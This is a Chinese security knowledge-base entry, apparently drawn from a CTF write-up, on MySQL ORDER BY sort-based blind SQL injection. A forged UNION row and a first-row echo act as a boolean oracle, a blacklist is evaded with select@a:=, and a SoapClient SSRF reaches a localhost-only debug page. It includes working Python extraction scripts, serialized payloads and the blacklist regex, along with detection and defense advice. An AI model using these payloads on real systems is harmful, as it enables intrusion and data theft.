---
id: web-generic-sqli-union-row-order-by-sort-first-row-echo-blind
title: MySQL 排序盲注：UNION SELECT 造猜测行与原记录行按 ORDER BY 比较列排序，页面只回显第一行 → 用回显翻转作布尔 oracle 逐字节恢复列值（select@a:= 绕过黑名单）
type: scenario
domain: web
path: web/generic/sqli
technique: union-row-order-by-sort-first-row-echo-blind-oracle
tags:
- sql-injection
- mysql
- blind
- order-by
- union-select
- sort-oracle
- byte-by-byte
- filter-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1411
  verified_at: '2026-12-20T07:30:40+08:00'
  notes: 已对照原文及6张截图核对（图01 phpinfo soap enabled；图02 index.php echo $auth->verify()；图03 SoapClient __call/__doRequest 栈；图04/05 exp.py 逐字节输出 1 b'2'/3 b'99'/4 b'FLAG{...}'/5 b'ADMIN@DEMO.COM'）；已修正 oracle 翻转边界为严格大于（guess > secret，等值不翻转，脚本翻转后取 c-1）及“短串排在等长前缀之前”笔误；列数探测、黑名单 regex、select@a:= 旁路与原文一致；未实际复现
url: /docs/web/generic/sqli/web-generic-sqli-union-row-order-by-sort-first-row-echo-blind/
draft: false
kb_aliases:
- ORDER BY 排序盲注
- order by 注入盲注
- union select order by 猜字段
- 排序比较逐字节读数据
- 首行回显 排序 oracle
- ORDER BY 列排序盲注
- select@a:= 绕过
---

## 一句话结论

当注入点没有回显位、报错不出、页面只把 `fetch_assoc()` 第一行的某个字段 `echo` 出来时，可用 `' union select @a:=0x<猜测前缀>, ... order by N#` 多造一行：MySQL 对 UNION 结果集按第 N 列排序（我们的十六进制猜测串 vs 原记录第 N 列），谁值小谁排第一，被回显的那行就在“原记录值”和“我们的 UNION 行”之间切换——以该翻转作为布尔 oracle，对每列从左到右逐字节试探并累积前缀，即可恢复整行列值（示例恢复出第 4 列 `FLAG{...}` 与第 5 列 `ADMIN@DEMO.COM`）。

## 原理

- **场景**：`$sql = "SELECT * FROM `T` WHERE `ID`='$uid'"`，`$uid` 单引号逃逸可控；应用 `$result->fetch_assoc()` 后只 `echo $result[COLUMN_USERNAME]`（只显示第一行的一列），无回显位、无报错输出，且 `sleep/benchmark` 等被黑名单挡住，不能常规报错/时间盲注。
- **UNION 造行 + ORDER BY 排序**：注入 `uid=2' union select @a:=0x..., '<aaa></aaa>', 0, 0, 0 order by N#`。UNION SELECT 提供与原表同构（5 列）的一行；`ORDER BY N` 作用于 UNION 之后的结果集，按第 N 列对“原记录行”和“猜测行”升序排序：原记录第 N 列是待解的 varchar，猜测行第 N 列是 `@a:=0x<bytes>` 这个二进制串（十六进制字面量），MySQL 按字节字典序比较。
- **oracle 来自“谁是第一行”**：`fetch_assoc()` 只取排序后第一行。若 `guess <= secret`（含与前缀等值），猜测行排前，`echo` 的是猜测行的第 5 列（pos≠4 时为占位值 `0`，pos=4 时就是猜测字节本身）；若 `guess > secret`（严格大于），原记录行排前，`echo` 原记录第 5 列 `ADMIN@DEMO.COM`（脚本翻转后取 `c-1`，说明等值不翻转）。
- **oracle 观测通道**：攻击者看不到 sqldebug.php 的 `echo` 本身——它被当成本机 SOAP 调用的响应交给 SoapClient 解析。文章脚本把 index.php 响应文本是否含 `got no XML document`（SoapClient 解析非 XML 响应抛出的 SoapFault 文案）作为翻转位：含 ⇔ 原记录行排前 ⇔ `guess > secret`（严格大于；等值时猜测行仍排前）。列数不对导致 500 时同样凭 index.php 响应里的 `Internal Server Error` 判列数。
- **逐字节恢复**：维护已恢复前缀字节 `r`，令 guess = `r + [c]`（`0x` + hex）。对 c 从 `0x19` 递增到 `0x7f`：当 oracle 首次翻转时，说明 c 已超过真实字节，取 `c-1` 追加进 `r`；`c==0x19` 即该列结束（或达到最大长度）。对 `order by 1/3/4/5` 逐列重复，得到每列整串（文章脚本只解了第 0、2、3、4 列即列 1/3/4/5）。
- **列数判定**：`union select` 列数与 `SELECT *` 不符会使 SQL 报错（文章页面直接 Internal Server Error）——逐次加占位列直到不再 500，得到 5 列。
- **黑名单旁路**：示例黑名单 `preg_match('/information_schema|database|sleep|benchmark|select(\/\*|[\(`\x00-\x20])/i', $uid)` 拦 `select` 后跟空白、`/*`、`(`、反引号；但 payload 写 `union select@a:=0x...`，`select` 后紧跟 `@`（用户变量赋值）不在字符集内，绕过 `select ` 的检测；`information_schema`/`database`/`sleep`/`benchmark` 被禁，故改用 ORDER BY 排序盲注而不是报错/时间盲注。
- **入口可达性（本文语境）**：该 sqldebug.php 仅允许 `$_SERVER['REMOTE_ADDR']==='127.0.0.1'`，攻击者经 PHP 反序列化 SoapClient 的 `__call` SSRF 从本机发起请求（location 直接带 `?uid=<payload>` 查询串），才把这条注入打通（SoapClient 原语见关联卡）。

## 触发条件

- 字符串型 SQL 注入（单引号可闭合，`#` 等注释可用），页面为“静音/无回显”型：只输出结果第一行某列，错误与数据都不可见。
- UNION SELECT 可用（列数可猜/已知）且 MySQL 支持用户变量 `@a:=`（5.x）。
- 排序比较可被观察到：回显列在两行间有可区分差异（原记录值 vs 我们的占位列/占位值），或上层错误文本可区分（如 SoapClient 的 `got no XML document`）。
- 黑名单（若存在）可被 `select@a:=` 这类写法规避；也可只用 `order by` 与 `union select` 关键字。
- 需要从 127.0.0.1 才能访问的注入点（如只信 REMOTE_ADDR 的调试页）时，先有 SSRF 原语（如 SoapClient）将其打通。

## 利用步骤

1. 确认注入：`uid=1'` 与 `uid=1'#` 响应差异；确认 `union select` 可用。
2. 定列数：不断用 `uid=1' union select 1,2,...,k#` 观察是否 500（列数不对即报错），得到 k=5。
3. 确认 oracle：`uid=2' union select @a:=0x30,'<aaa></aaa>',0,0,0 order by 4#`，改 `0x30` 为不同值，观察回显/错误文本是否翻转（哪一侧代表 guess 小于 secret）。
4. 逐列逐字节脚本：对 pos ∈ {0,2,3,4}，`tpl=['0', "'<aaa></aaa>'", '0','0','0']`；对 c 从 0x19 到 0x7f：`tpl[pos]='0x'+hexlify(bytes(r+[c]))`，请求 `uid=2' union select @a:=... ,'<aaa></aaa>',... + order by +(pos+1)#`，oracle 翻转则 `r+=[c-1]` 并 break；c==0x19 则 done。
5. 得到列值：第1列 `2`、第2列空、第3列 `99`、第4列 password `FLAG{UN10N_S313CT_0RD3R_13Y}`、第5列 username `ADMIN@DEMO.COM`。
6. 若入口是仅本机可访问的 sqldebug.php：先用 `O:10:"SoapClient":3:{s:3:"uri";...;s:8:"location";s:..:"http://127.0.0.1/sqldebug.php?uid=<payload>";s:13:"_soap_version";i:1;}` base64 放进可反序列化参数（cookie/GET），触发 `__call` 发 SOAP 请求，payload 随 query 进入 sqldebug。
7. 优化：排序比较是单调的，可对 c 二分（约 7 次/字符）代替线性扫描（约 40+ 次/字符）。

## PoC

```python
# 文章 exp.py 摘要：请求 index.php，auth cookie 是序列化的 SoapClient，location 的 query 带 uid 注入串
import requests, base64, binascii
from urllib.parse import quote

url = "http://target/index.php"
for pos in [0, 2, 3, 4]:                       # 只解第 1/3/4/5 列
    tpl = ['0', "'<aaa></aaa>'", '0', '0', '0']
    r = []
    done = False
    while not done and len(r) <= 40:
        for c in range(0x19, 0x7F):
            tpl[pos] = '0x' + binascii.hexlify(bytes(r + [c])).decode()
            ssrfurl = ("http://127.0.0.1/sqldebug.php?uid=2'union+select@a:="
                       + ','.join(tpl) + "+order+by+" + str(pos + 1) + "%23")
            serial = ('O:10:"SoapClient":3:{s:3:"uri";s:3:"abc";s:8:"location";s:'
                      + str(len(ssrfurl)) + ':"' + ssrfurl + '";s:13:"_soap_version";i:1;}')
            auth = quote(base64.b64encode(serial.encode()))
            resp = requests.get(url, cookies={'auth': auth})
            if 'got no XML document' in resp.text:   # 翻转位：原记录行排前 ⇔ guess > secret（等值不翻转）
                if c == 0x19:
                    done = True
                else:
                    r += [c - 1]
                break
        print(pos + 1, bytes(r))
# 输出：1 b'2' / 3 b'99' / 4 b'FLAG{UN10N_S313CT_0RD3R_13Y}' / 5 b'ADMIN@DEMO.COM'
```

```python
# 列数探测 columns.py 摘要：列数不对时响应含 500 文案，补占位列直到不再报错 → 5 列
import requests, base64
from urllib.parse import quote

tpl = ["1"]
while True:
    ssrfurl = "http://127.0.0.1/sqldebug.php?uid=1'and+0+union+select@a:=" + ','.join(tpl) + "%23"
    serial = 'O:10:"SoapClient":3:{s:3:"uri";s:3:"abc";s:8:"location";s:' + str(len(ssrfurl)) + ':"' + ssrfurl + '";s:13:"_soap_version";i:1;}'
    auth = quote(base64.b64encode(serial.encode()))
    resp = requests.get("http://target/index.php", cookies={'auth': auth})
    if 'Internal Server Error' not in resp.text:
        break
    tpl += ["1"]
print(len(tpl))   # 5
```

```text
# 排序比较示例（column 4 = password）：
uid=2'union+select@a:=0x464c41477b554e31304c,0,'<aaa></aaa>',0,0,0+order+by+4%23
# 若猜前缀 0x464c41477b554e31304c 小于真实 password → 猜测行第一 → 回显变化
```

## 变体与关联

- **SoapClient SSRF 入口**：仅 127.0.0.1 可访问的注入点（如只信 `REMOTE_ADDR` 的调试页）需先经 PHP 反序列化 SoapClient 的 `__call` SSRF 打通，见 [[web-php-native-class-soapclient-call-ssrf-crlf]] 与 [[web-php-deserialization-session-soapclient-crlf-ssrf]]；本文的变体是把注入放 `location` 的 query 串（`http://127.0.0.1/sqldebug.php?uid=...`），不需要 CRLF 造头，证明 SSRF 本身即可把参数送进本机接口。
- **同族 ORDER BY 侧信道**：[[ctf-web-order-by-password-sort-position-blind-oracle-register]]（按 password 排序列表的位置比较，无 SQLi）、[[ctf-web-order-by-row-permutation-combinatorics-single-shot-blind-guess]]（排序行排列做编码信道）——本卡是注入行/原行的排序比较 + 首行回显翻转 oracle，无注入不可用。
- **同族手法**：[[web-generic-sqli-order-by-union-lexicographic-blind]]（登录表单版 ORDER BY 字典序盲注：候选串直接写 `union select 1,1,'<候选>' order by 3#`，回显 `admin` vs `1`）；`select` 后紧跟 `@` 仍能执行的 MySQL 词法细节见 [[web-generic-sqli-mysql-select-prefix-unary-literal-token-bypass]]（`select+user`/`select!user`/`select@user` 同类）。
- **奇偶/前缀细节**：`@a:=0x...` 是 MySQL 用户变量赋值（UNION 列里可直接写）；也可用 `select 'guess' union select password ... order by` 的其他排列。二分时注意前缀等值时的排序细节：短串排在等长前缀之前（'abc' < 'abcd'）。
- **边界**：页面把多行都显示、或回显列在两行间无差异且无错误可辨时 oracle 不成立；MySQL 8 用户变量赋值仍可用但语义有告警；只有布尔条件无排序（不能 UNION）时退回普通布尔盲注。

## 检测与防御

- **检测**：请求参数出现 `order+by`/`order by`、`union`（含 `union+select@`、`select@a:=` 这种紧贴 `@` 的变形）、`@a:=`、连续的 `0x<hex>` 前缀；单 IP 大量递增/二分式的重复请求；错误日志出现 union 列数不符导致的 500/语法错误；WAF 对 `union\s+select` 需覆盖 `select@`（无空白）变体。
- **防御**：参数化查询/预编译，`uid` 强制数字；不要用字符串拼接 SQL；关闭 `display_errors`、统一错误页（避免 500 差异）；数据库账号最小权限（不给 `FILE` 等，用不到 information_schema 也应限制）；调试脚本不要暴露在可路由端口（仅内网）并且不要仅凭 `REMOTE_ADDR` 做安全边界（配合鉴权）。
- **应急**：确认被盲注读取的数据范围，轮换可能泄露的账号口令；修掉注入点与调试页面。
